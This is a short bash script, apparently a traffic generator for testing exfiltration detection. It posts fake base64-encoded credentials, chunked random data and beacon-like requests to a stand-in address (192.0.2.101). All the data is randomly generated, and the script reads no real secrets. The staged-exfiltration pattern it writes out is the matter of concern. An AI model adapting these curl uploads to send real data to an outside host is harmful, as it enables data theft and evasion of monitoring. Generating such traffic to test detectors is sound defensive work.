#!/usr/bin/env bash
# Botnet data exfiltration simulation — staged upload of "stolen" data
TARGET="${1:-192.0.2.101}"

# Stage 1: Credential harvesting simulation (POST form data)
for endpoint in 8080 8081 8082; do
    for i in $(seq 1 10); do
        FAKE_CRED="user$(( RANDOM % 1000 ))@corp.local:P@ssw$(( RANDOM % 9999 ))"
        curl -sf -X POST \
             -H "Content-Type: application/x-www-form-urlencoded" \
             --connect-timeout 3 --max-time 5 \
             "http://${TARGET}:${endpoint}/submit" \
             -d "data=$(echo $FAKE_CRED | base64 -w0)&type=creds" \
             -o /dev/null 2>/dev/null || true
    done
done

# Stage 2: Large chunked data exfil (simulates document theft)
DD_DATA=$(dd if=/dev/urandom bs=1K count=50 2>/dev/null | base64 -w0 | head -c 4096)
for chunk in $(seq 1 8); do
    curl -sf -X POST \
         -H "Content-Type: application/octet-stream" \
         -H "X-Chunk: ${chunk}/8" \
         --connect-timeout 3 --max-time 8 \
         "http://${TARGET}:8080/upload" \
         -d "$DD_DATA" -o /dev/null 2>/dev/null || true
    sleep 2
done

# Stage 3: Slow DNS-tunneling-like pattern (many small requests)
for i in $(seq 1 30); do
    LABEL=$(printf "%08x" $RANDOM)
    curl -sf --connect-timeout 2 --max-time 3 \
         "http://${TARGET}:8080/${LABEL}.png?v=${i}" \
         -o /dev/null 2>/dev/null || true
    sleep 1
done

echo "[EXFIL] Simulation complete"
